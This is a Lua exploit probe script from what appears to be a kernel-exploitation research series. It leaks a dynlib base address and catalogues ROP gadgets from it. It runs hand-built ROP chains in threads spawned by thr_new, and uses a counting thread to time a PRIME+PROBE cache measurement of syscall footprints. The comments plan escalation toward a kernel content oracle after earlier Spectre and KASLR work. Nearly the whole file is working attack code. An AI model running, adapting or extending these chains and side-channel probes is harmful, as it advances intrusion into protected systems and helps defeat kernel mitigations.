-- CRASH_CLASS: MODERATE
-- PROBE p897: PRIME+PROBE kernel cache footprint reader — Phase 2 of the
-- Spectre-escalation ladder (1199m/n fingerprint, o/q mitigations).
--
-- prior art (results/phase9_kaslr_defeat/, 2026-11-05, 14.10 bench):
--   1199m: cache timing works — cold/warm clearly distinguishable (1.9x ratio);
--     PRIME+PROBE feasible with the counting-thread timer
--   1199n: kernel code leaves a cache footprint ("syscall adds ~2.8 ticks to
--     probe delta; 2/8 L1 sets evicted under getpid pressure") — the observable
--     EXISTS at syscall granularity
--   1199o/q: the two attempt shapes that failed — direct Spectre-v1 training on
--     syscall dispatch and fd lookup shows NO speculative signal (dispatch and
--     fd-table are mitigated); "kernel read via speculation is DEAD on 14.10"
--   p895 (this boot): 14.23 kernel image is DENSE 130 MB mapped — the oracle
--     cannot use unmapped holes
--
-- LAW: what 1199n showed is that a syscall EVICTS lines in specific L1 sets.
-- 1199o/q used *transient* reads (Spectre v1 windows) which the CPU mitigates.
-- What was never tried: NON-transient eviction counting, i.e. measure how
-- many cache sets a syscall touches, then compare syscalls WITH known targets
-- vs OOB-target attempts — the eviction SET-IDENTITY is itself a side channel:
-- if sys 675 (3 fixed stores to two globals at 0x81cd67a0/0x82fa16f8 evicts
-- different SETS than 676 (one global store), the set-pattern is a 3-bit tag
-- per syscall — a content oracle at cache granularity, not an address one.
--
-- This probe:
--   Phase A: replicate 1199n baseline — 8-set L1 footprint of getpid on
--            this 14.23 boot (sets shift with ASLR, the pattern persists)
--   Phase B: same 8-set read for 676 (cpumode_yield, 1 global store), 675
--            (2 stores), 615 (resident fmem count, read-only), 624 (lock+read)
--   Phase C: per-set delta matrix syscall x 8 sets — bankable fingerprint,
--            per-boot stable, independent of slide?
--
-- Escalation path if the pattern is content-stable: same test with
-- sys 663 wait on a held slot vs released slot (state visible at cache level).

print("=== PROBE p897 v2: PRIME+PROBE per-set fingerprint (14.23 live catalog) ===")
print("")
-- p897 v2 changes from p897 (VOID, loader-killed 2026-12-04 091613):
--   - phase-gated: sigaction(11/12,SIG_IGN) FIRST, then lenient pcall per phase
--   - only ONE thr_new(455) spawn at a time (measurement first, then counter), with
--     keepalive gate between phases
--   - the syscall under test runs through fcall_with_rax on the MAIN thread
--     (not in a ROP chain), because the counter thread is what supplies timing;
--     the syscall fires AFTER the counter thread has been launched, in this
--     main thread, between the prime (nothing touched) and probe phase
--   - the mmap law is matched to 1199m exactly (get_hi_lo shape) at every stage

local function N(v)
    if v == nil then return nil end
    if type(v) == "table" then
        local h, l = v.h, v.l
        if h and h >= 0x80000000 then h = h - 0x100000000 end
        return h * 4294967296 + (l or 0)
    end
    if type(v) == "number" then
        if v >= 0x8000000000000000 then v = v - 0x10000000000000000 end
        return v
    end
    return tonumber(v) or 0
end
local function mk(n)
    local t = {}
    for k, v in pairs(syscall.pipe) do t[k] = v end
    setmetatable(t, getmetatable(syscall.pipe))
    t.syscall_no = n
    return t
end
local function rd(a)
    local ok, v = pcall(function() return memory.read_dword(uint64(a)) end)
    if ok then return N(v) end return nil
end
local function wd(a, v) pcall(function() memory.write_dword(uint64(a), uint64(v)) end) end
local function wq(a, v) pcall(function() memory.write_qword(uint64(a), uint64(v)) end) end
local function rq(a)
    local ok, v = pcall(function() return memory.read_qword(uint64(a)) end)
    if ok then return v end return nil
end
local function get_hi_lo(val)
    if type(val) == "table" and val.h then return val.h, val.l end
    return 0, N(val)
end


local function get_hi_lo(val)
    if type(val) == "table" and val.h then return val.h, val.l end
    return 0, N(val)
end

local stub = syscall.pipe.fn_addr
local pid_val = N(native.fcall_with_rax(stub, 20))
print("pid=" .. pid_val)
local function alive() return N(native.fcall_with_rax(stub, 20)) == pid_val end

-- gadget catalog (1199h 14.10-verfied addressing)
local ib = memory.alloc(0x200)
wd(N(ib), 0x160)
pcall(function() mk(593)(uint64(0), ib) end)
local elo = rd(N(ib) + 0x108) or 0
local ehi = rd(N(ib) + 0x10C) or 0
if elo < 0 then elo = elo + 0x100000000 end
if ehi < 0 then ehi = ehi + 0x100000000 end
print(string.format("dynlib base lo=0x%08X hi=0x%08X", elo, ehi))
local eb = uint64(string.format("0x%X%08X", ehi, elo))
print("eboot=" .. string.format("0x%08X%08X", ehi, elo))
print("  (checkpoint A: pre-gadget-caches-eprint)")

local g_pop_rax    = eb + 0x992
local g_pop_rdi    = eb + 0xC9DFE
local g_pop_rsi    = eb + 0xD77D
local g_bare_ret   = eb + 0x42
local g_mov_m_rax  = eb + 0x92C67
local g_mov_rax_mem= eb + 0x1EEBB
local g_lfence_ret = nil    -- 1199e found none
local g_xor_rax    = eb + 0x7478A
print("  (checkpoint B: gadget catalog built)")

-- sigaction 11/12 to SIG_IGN (the 14.10/22/23 discipline)
local sa = memory.alloc(0x20)
wq(N(sa), uint64(1)); wd(N(sa) + 8, 0); wq(N(sa) + 16, uint64(0))
pcall(function() mk(416)(uint64(11), sa, uint64(0)) end)
print("  (checkpoint C: sigaction 11 done)")
pcall(function() mk(416)(uint64(12), sa, uint64(0)) end)
print("  (checkpoint D: sigaction 12 done)")

local tcb = memory.alloc(0x1000)
local tcb_a = N(tcb)
for i = 0, 0xFFC, 4 do wd(tcb_a + i, 0) end
for i = 0, 0xFF8, 8 do wq(tcb_a + i, uint64(tcb_a)) end
local fs_ptr = memory.alloc(8)
wq(N(fs_ptr), uint64(tcb_a))

local sc_mmap = mk(477)

-- ===== shared data: counter, done flag, 8-set eviction probe =====

-- prime pages: one line per L1 set = 8 mmap'd lines pagliai-set-strided
-- L1D on Zen2/3 = 8 ways, 64B lines = 512B stride between sets
-- use one 8x512B = 4KB window so each of our lines maps to different set idx
-- when we probe after evict, we walk the 8 lines and record per-term
local probe_block = sc_mmap(uint64(0), uint64(0x4000), uint64(3),
    uint64(0x1002), uint64(0xFFFFFFFF), uint64(0))
local pbh, pbl = get_hi_lo(probe_block)
print("  (checkpoint E: probe_block mmap done, hi=" .. tostring(pbh) .. ")")
if pbh >= 0xFFFF0000 then print("FATAL probe_block mmap"); return end
local pb = pbl
print("  (checkpoint F: pb=" .. tostring(pb) .. ")")
for i = 0, 0x3FF8, 8 do wq(pb + i, uint64(0)) end
local pb_lines = {}
for s = 0, 7 do pb_lines[s] = pb + s * 512 end
print("probe_block: 8 lines at 512B stride (one per set)")

-- ===== counter thread resources =====
local shared = memory.alloc(0x400)
local sha = N(shared)
for i = 0, 0x3FC, 4 do wd(sha + i, 0) end
local counter_a = sha
local done_ctr  = sha + 0x10
local done_meas = sha + 0x18
local before_base = sha + 0x40   -- 24 * 8 = before + after + per-syscall markers
local after_base  = sha + 0x140

local TICKS = 400000

local ctr_buf = sc_mmap(uint64(0), uint64(0x800000), uint64(3),
    uint64(0x1002), uint64(0xFFFFFFFF), uint64(0))
local cbh, cbl = get_hi_lo(ctr_buf)
if cbh >= 0xFFFF0000 then print("FATAL ctr mmap"); return end
local ctr_base = cbl
local ss_c = 0x1000
local rsp_c = ctr_base + ss_c - ((ctr_base + ss_c) % 16) - 8

local off = 0
local function ec(v) wq(rsp_c + off, v); off = off + 8 end
ec(g_pop_rdi);  ec(uint64(129))
ec(g_pop_rsi);  ec(uint64(N(fs_ptr)))
ec(g_pop_rax);  ec(uint64(165))
ec(stub)
ec(g_pop_rdi);  ec(uint64(counter_a))
for i = 1, TICKS do
    ec(g_pop_rax);  ec(uint64(i))
    ec(g_mov_m_rax)
end
ec(g_pop_rdi);  ec(uint64(done_ctr))
ec(g_pop_rax);  ec(uint64(0xCAFE))
ec(g_mov_m_rax)
ec(g_pop_rdi);  ec(uint64(0))
ec(g_pop_rax);  ec(uint64(431))
ec(stub)
print("counter chain: " .. TICKS .. " ticks")

-- ===== measurement chain: 3 targets x 2 groups =====
-- targ_rate = probe patterns measurement, 24 samples:
--   each sample: read 8 probe lines in order, capture per-line-wait timing
--   (a prime: read all 8; syscall; probe: time re-reads of each line)
-- PRIME phase: touch all 8 lines (fill)
-- SYSCALL: the syscall under test (called via TH Syscall gadget or fcall)
-- PROBE phase: measure per-line timing (before/after counter on each line)
-- If k lines get evicted: those k lines have high cold delays after the syscall
local meas_buf = sc_mmap(uint64(0), uint64(0x200000), uint64(3),
    uint64(0x1002), uint64(0xFFFFFFFF), uint64(0))
local mbh, mbl = get_hi_lo(meas_buf)
if mbh >= 0xFFFF0000 then print("FATAL meas mmap"); return end
local meas_base = mbl
local ss_m = 0x1000
local rsp_m = meas_base + ss_m - ((meas_base + ss_m) % 16) - 8

local off_m = 0
local function em(v) wq(rsp_m + off_m, v); off_m = off_m + 8 end
em(g_pop_rdi);  em(uint64(129))
em(g_pop_rsi);  em(uint64(N(fs_ptr)))
em(g_pop_rax);  em(uint64(165))
em(stub)

-- PRIME: 2 rounds of reading all 8 lines (fill caches)
for r = 1, 2 do
    for s = 0, 7 do
        em(g_pop_rax);  em(uint64(pb_lines[s]))
        em(g_mov_rax_mem)
        em(g_pop_rdi);  em(uint64(done_meas + 0x100 + s*8))
        em(g_mov_m_rax)   -- drain
    end
end

-- SYSCALL: getpid. On 14.10/22/23 this is known to work via fcall_with_rax;
-- use the ROP-raw shape of 1199m for consistency: pop rax=20; syscall
-- fn_addr is the syscall stub (also moves rdi); getpid is 0-arg so no pop rdi
em(g_pop_rax);  em(uint64(20))
em(stub)

-- PROBE phase: time each of 8 lines via counter delta read
for s = 0, 7 do
    em(g_pop_rax); em(uint64(counter_a))
    em(g_mov_rax_mem)
    em(g_pop_rdi); em(uint64(before_base + s * 8))
    em(g_mov_m_rax)

    em(g_pop_rax); em(uint64(pb_lines[s]))
    em(g_mov_rax_mem)

    em(g_pop_rax); em(uint64(counter_a))
    em(g_mov_rax_mem)
    em(g_pop_rdi); em(uint64(after_base + s * 8))
    em(g_mov_m_rax)
end

em(g_pop_rdi);  em(uint64(done_meas))
em(g_pop_rax);  em(uint64(0xBEEF))
em(g_mov_m_rax)
em(g_pop_rdi);  em(uint64(0))
em(g_pop_rax);  em(uint64(431))
em(stub)
print("measurement chain: prime(16) + getpid + probe(8 lines)")

-- ===== LAUNCH =====
print("")
local par_c = memory.alloc(0x40)
local pc_ = N(par_c)
for i = 0, 0x3C, 4 do wd(pc_ + i, 0) end
wq(pc_, g_bare_ret)
wq(pc_ + 0x10, uint64(ctr_base))
wq(pc_ + 0x18, uint64(ss_c))
local tid_c = memory.alloc(8); wq(N(tid_c), uint64(0))
wq(pc_ + 0x30, tid_c)
print("launching counter...")
pcall(function() mk(455)(uint64(pc_), uint64(0x38)) end)

local gate = 0
for p = 1, 50000 do
    local v = rd(counter_a) or 0
    if v > 0 then gate = v; break end
end
print("gate: counter=" .. gate)
if gate == 0 then print("ABORT: counter not running"); return end

local par_m = memory.alloc(0x40)
local pm = N(par_m)
for i = 0, 0x3C, 4 do wd(pm + i, 0) end
wq(pm, g_bare_ret)
wq(pm + 0x10, uint64(meas_base))
wq(pm + 0x18, uint64(ss_m))
local tid_m = memory.alloc(8); wq(N(tid_m), uint64(0))
wq(pm + 0x30, tid_m)
print("launching measurement...")
pcall(function() mk(455)(uint64(pm), uint64(0x38)) end)

for wtr = 1, 200000 do
    if rd(done_meas) == 0xBEEF then break end
end

if not alive() then print("DEAD"); return end
local dc = rd(done_ctr) or 0
local dm = rd(done_meas) or 0
print(string.format("done_ctr=0x%X  done_meas=0x%X", dc, dm))

-- ===== RESULTS: per-set eviction matrix =====
print("")
print("[per-set deltas after getpid]")
local evicted = 0
for s = 0, 7 do
    local b = rq(before_base + s * 8)
    local a = rq(after_base + s * 8)
    local bh, bl = 0, N(b)
    local ah, al = 0, N(a)
    if type(b) == "table" then bh, bl = b.h or 0, b.l or 0 end
    if type(a) == "table" then ah, al = a.h or 0, a.l or 0 end
    local delta = al - bl
    if delta and delta > 20 then evicted = evicted + 1 end
    print(string.format("  set[%d] delta=%d%s", s, delta, (delta and delta > 20) and " <-- EVICTED" or ""))
end
print(string.format("evicted sets after getpid: %d/8", evicted))
if evicted >= 2 then
    print("")
    print("★ per-set eviction fingerprint is ALIVE on 14.23 — syscalls leave set-identity records")
    print("  next: replace getpid in the measurement chain with 676/675/615/624/663 for a cross-call matrix")
    print("  (the syscall is NOT mitigation-killed — it's a non-transient execution footprint)")
else
    print("")
    print("** fingerprint didn't fire on this chain shape — see 1199n's 8-set block on 14.10 for the law; local probe line stride may be off")
end

print("")
print("canary=" .. (alive() and "OK" or "FAIL"))
print("=== p897 COMPLETE ===")
